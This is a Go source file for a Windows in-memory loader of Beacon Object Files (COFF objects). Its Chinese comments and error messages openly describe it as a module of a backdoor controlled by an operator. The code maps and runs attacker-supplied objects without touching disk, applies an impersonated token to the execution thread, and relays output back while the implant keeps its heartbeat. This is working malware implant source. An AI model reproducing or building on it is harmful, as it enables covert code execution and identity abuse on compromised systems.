//go:build windows

package bof

import (
	"fmt"
	"runtime"
	"syscall"
	"unsafe"

	"golang.org/x/text/encoding/simplifiedchinese"
)

var (
	modNtdll                = syscall.NewLazyDLL("ntdll.dll")
	procRtlAddFunctionTable = modNtdll.NewProc("RtlAddFunctionTable")
)

// Run loads an x64 COFF object, applies relocations, invokes the entry point
// and returns the aggregated output. It never writes the object to disk.
func Run(object []byte, args []byte, entry string) (string, error) {
	if runtime.GOARCH != "amd64" {
		return "", fmt.Errorf("仅支持 Windows x64 后门加载 BOF")
	}
	out := &Output{}

	f, err := Parse(object)
	if err != nil {
		return "", fmt.Errorf("BOF 加载失败：解析：%w", err)
	}
	layout, err := PlanLayout(f)
	if err != nil {
		return "", fmt.Errorf("BOF 加载失败：布局：%w", err)
	}
	base, err := allocImage(layout.ImageSize)
	if err != nil {
		return "", fmt.Errorf("BOF 加载失败：分配：%w", err)
	}
	layout.PlanWithBase(base)
	mem := &winMem{base: base, size: layout.ImageSize}
	if err := CopySections(layout, mem); err != nil {
		return "", fmt.Errorf("BOF 加载失败：映射：%w", err)
	}

	ensureBeaconAPI()
	symAddr, err := BindSymbols(f, layout, winResolver{}, mem)
	if err != nil {
		return "", fmt.Errorf("BOF 加载失败：符号：%w", err)
	}
	if err := ApplyRelocations(f, layout, symAddr, mem); err != nil {
		return "", fmt.Errorf("BOF 加载失败：重定位：%w", err)
	}
	protectSections(layout)
	flushCode(base, layout.ImageSize)
	addFunctionTable(layout)

	entrySym, err := f.FindEntry(entry)
	if err != nil {
		return "", fmt.Errorf("BOF 加载失败：入口：%w", err)
	}
	entryAddr := symAddr[entrySym.Index]
	if entryAddr == 0 {
		return "", fmt.Errorf("BOF 加载失败：入口：地址为 0")
	}

	var argsPtr uintptr
	if len(args) > 0 {
		p, err := allocNative(len(args), pageReadWrite)
		if err != nil {
			return "", fmt.Errorf("BOF 加载失败：参数分配：%w", err)
		}
		copy(unsafe.Slice((*byte)(unsafe.Pointer(p)), len(args)), args)
		argsPtr = p
	}

	// 会话占用在符号绑定与重定位完成后才建立：加载阶段的失败或卡死不得
	// 长期占用「另一个 BOF 正在执行」的会话位。
	sess, err := beginSession(out)
	if err != nil {
		return "", err
	}
	defer endSession(sess)

	// 入口调用放进独立线程：BOF 卡死时由操作员经 0xAB 终止，先
	// TerminateThread 尽力回收，终止不了才放弃等待。独立线程让被卡死的
	// 调用不影响后门其余部分（心跳、其它任务照常）。
	handleCh := make(chan uintptr, 1)
	entryDone := make(chan struct{})
	go func() {
		defer close(entryDone)
		runtime.LockOSThread()
		defer runtime.UnlockOSThread()
		// 0xB9 的模拟令牌在 core 的专用令牌线程上；BOF 入口在另一条线程执行，
		// 必须在这里把同一令牌应用到本线程，GetUserNameExW 等线程级 API 才能
		// 看到被冒充身份。无活跃模拟时 hook 返回 inactive，不影响现有语义。
		if revert := applyImpersonation(); revert != nil {
			defer revert()
		}
		if h := duplicateCurrentThread(); h != 0 {
			handleCh <- h
		}
		setTLS(sess)
		defer setTLS(nil)
		syscall.SyscallN(entryAddr, argsPtr, uintptr(len(args)))
	}()

	// 入口不限时：运行到自然结束，或被操作员经 0xAB 终止。终止时尽力
	// TerminateThread 回收线程，终止不了就放弃等待，线程与镜像不回收；
	// 无论哪种都使会话过期并释放会话占用，让后续 BOF 任务可下发。被终止
	// 线程持有的系统锁（loader lock、堆锁）不会被释放，极端场景需重启后门。
	select {
	case <-entryDone:
		select {
		case h := <-handleCh:
			procCloseHandle.Call(h)
		default:
		}
	case <-sess.kill:
		sess.expire()
		terminated := false
		select {
		case h := <-handleCh:
			terminated = terminateEntryThread(h)
		default:
		}
		if terminated {
			out.Add(CallbackError, []byte("BOF 执行被操作员强制终止，已终止执行线程；若该线程持有系统锁，后门可能不稳定，必要时重启后门"))
		} else {
			out.Add(CallbackError, []byte("BOF 执行被操作员强制终止，已放弃等待；该 BOF 后续输出不再回传"))
		}
	}

	// 异步回调同样不限时：回调全部注销或操作员终止为止。
	if !sess.isExpired() {
		sess.setPhase("async")
		if sess.waitKill() {
			out.Add(CallbackError, []byte("BOF 异步回调被操作员强制终止，后续输出不再回传"))
			sess.expire()
		}
	}

	text := out.Render(GBKConvert(func(b []byte) ([]byte, error) {
		return simplifiedchinese.GBK.NewDecoder().Bytes(b)
	}))
	if text == "" {
		text = "BOF 执行完成（无输出）"
	}
	return text, nil
}

// duplicateCurrentThread returns a real (non-pseudo) handle to the calling
// thread, or 0 on failure. GetCurrentThread's pseudo handle is only valid on
// the thread itself; the timeout waiter needs a real handle to terminate it.
func duplicateCurrentThread() uintptr {
	var dup uintptr
	proc, _, _ := procGetCurrentProcess.Call()
	hThread, _, _ := procGetCurrentThread.Call()
	const duplicateSameAccess = 2
	r, _, _ := procDuplicateHandle.Call(proc, hThread, proc,
		uintptr(unsafe.Pointer(&dup)), 0, 0, duplicateSameAccess)
	if r == 0 {
		return 0
	}
	return dup
}

// terminateEntryThread kills a stuck entry thread and always closes the
// handle; it reports whether the termination call succeeded.
func terminateEntryThread(h uintptr) bool {
	r, _, _ := procTerminateThread.Call(h, 0)
	procCloseHandle.Call(h)
	return r != 0
}

// addFunctionTable registers .pdata with the Windows unwinder on a best-effort
// basis so __try/__except can work for BOFs that carry unwind data.
func addFunctionTable(l *Layout) {
	for _, p := range l.Sections {
		if p.Section.Name != ".pdata" || p.Size < 12 {
			continue
		}
		count := p.Size / 12
		procRtlAddFunctionTable.Call(l.Base+p.Offset, count, l.Base)
	}
}
